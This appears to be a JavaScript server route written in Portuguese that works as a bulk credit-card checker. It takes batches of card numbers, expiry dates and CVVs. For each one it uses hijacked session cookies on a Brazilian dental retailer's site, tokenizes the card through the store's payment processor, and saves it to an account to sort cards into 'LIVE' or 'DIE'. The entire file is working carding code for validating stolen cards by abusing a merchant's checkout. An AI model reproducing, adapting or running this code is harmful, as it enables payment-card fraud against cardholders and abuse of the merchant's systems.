import { getCookies } from '../cookies-storage.js'

const SURYADENTAL_GRAPHQL_URL = 'https://www.suryadental.com.br/graphql'

async function getSuryadentalCookies() {
  const cookies = getCookies()
  if (cookies) {
    return cookies
  }
  throw new Error('Cookies não configurados. Configure em /cookies')
}

function formatCookies(cookieObj) {
  return Object.entries(cookieObj)
    .map(([k, v]) => `${k}=${v}`)
    .join('; ')
}

async function getTokenizerUrl(cookies) {
  const query = `query getPagarmeCardTokenizerUrl {
    getPagarmeCardTokenizerUrl
  }`

  const response = await fetch(SURYADENTAL_GRAPHQL_URL, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Cookie': formatCookies(cookies),
    },
    body: JSON.stringify({ query }),
  })

  const data = await response.json()
  const url = data?.data?.getPagarmeCardTokenizerUrl

  if (!url) {
    throw new Error('Suryadental não retornou URL do tokenizador')
  }

  return url
}

async function tokenizeCard(tokenizerUrl, numero, mes, ano, cvv) {
  const payload = {
    type: 'card',
    card: {
      number: numero,
      holder_name: 'CARD HOLDER',
      exp_month: String(parseInt(mes, 10)),
      exp_year: ano.slice(-2),
      cvv: cvv,
    },
  }

  const response = await fetch(tokenizerUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload),
  })

  const data = await response.json()
  const cardHash = data?.id

  if (!cardHash) {
    throw new Error('Mundipagg: tokenização falhou')
  }

  return cardHash
}

async function saveCustomerCard(cardHash, cookies) {
  const mutation = `mutation SaveCustomerCard($input: SaveCustomerCardInput!) {
    saveCustomerCard(input: $input) {
      success
      message
      card {
        id
        brand
        last_four_digits
      }
    }
  }`

  const response = await fetch(SURYADENTAL_GRAPHQL_URL, {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Cookie': formatCookies(cookies),
    },
    body: JSON.stringify({
      query: mutation,
      variables: {
        input: {
          card_hash: cardHash,
          is_primary: true,
        },
      },
    }),
  })

  const data = await response.json()
  const result = data?.data?.saveCustomerCard

  if (!result) {
    throw new Error('Suryadental: resposta inválida')
  }

  if (result.success) {
    const brand = result.card?.brand || 'unknown'
    const lastFour = result.card?.last_four_digits || '????'
    return { status: 'LIVE', mensagem: `LIVE — ${brand} final ${lastFour}` }
  } else {
    return { status: 'DIE', mensagem: `DIE — ${result.message || 'Recusado'}` }
  }
}

function validateCard(numero, mes, ano, cvv) {
  const numStr = String(numero).replace(/\D/g, '')
  const mesInt = parseInt(mes, 10)
  const anoInt = parseInt(ano, 10)
  const cvvStr = String(cvv).replace(/\D/g, '')

  return (
    numStr.length >= 12 && numStr.length <= 19 &&
    mesInt >= 1 && mesInt <= 12 &&
    anoInt >= 2000 &&
    cvvStr.length >= 3 && cvvStr.length <= 4
  )
}

async function validateCard_scan(linha) {
  const start = Date.now()

  try {
    if (!linha || typeof linha !== 'string') {
      return {
        linha: String(linha),
        status: 'ERROR',
        mensagem: 'Formato inválido',
        tempo_ms: 0,
      }
    }

    const [numero, mes, ano, cvv] = linha.split('|').map(s => s.trim()).slice(0, 4)

    if (!numero || !mes || !ano || !cvv) {
      return {
        linha,
        status: 'ERROR',
        mensagem: 'Formato: CC|MM|AAAA|CVV',
        tempo_ms: Date.now() - start,
      }
    }

    if (!validateCard(numero, mes, ano, cvv)) {
      return {
        linha,
        status: 'ERROR',
        mensagem: 'Cartão inválido',
        tempo_ms: Date.now() - start,
      }
    }

    const cookies = await getSuryadentalCookies()
    const tokenizerUrl = await getTokenizerUrl(cookies)
    const cardHash = await tokenizeCard(tokenizerUrl, numero, mes, ano, cvv)
    const { status, mensagem } = await saveCustomerCard(cardHash, cookies)

    return {
      linha,
      status,
      mensagem,
      tempo_ms: Date.now() - start,
    }
  } catch (err) {
    const errorMsg = err?.message || err?.toString?.() || 'Erro desconhecido'
    console.error(`❌ Erro ao validar ${linha}: ${errorMsg}`, err)
    return {
      linha,
      status: 'ERROR',
      mensagem: errorMsg || 'Erro ao validar cartão',
      tempo_ms: Date.now() - start,
    }
  }
}

export async function POST(request) {
  try {
    const body = await request.json()
    const { cards } = body

    if (!Array.isArray(cards) || cards.length === 0) {
      return Response.json(
        { error: 'cards deve ser um array não vazio' },
        { status: 400 }
      )
    }

    if (cards.length > 100) {
      return Response.json(
        { error: 'Máximo 100 cartões por requisição' },
        { status: 400 }
      )
    }

    console.log(`📥 Validando ${cards.length} cartões...`)

    const results = await Promise.all(cards.map(validateCard_scan))

    console.log(`✅ Validação concluída: ${results.length} resultados`)

    return Response.json({ results }, { status: 200 })
  } catch (err) {
    console.error('❌ Erro:', err.message)
    return Response.json(
      { error: `Erro ao processar: ${err.message}` },
      { status: 500 }
    )
  }
}
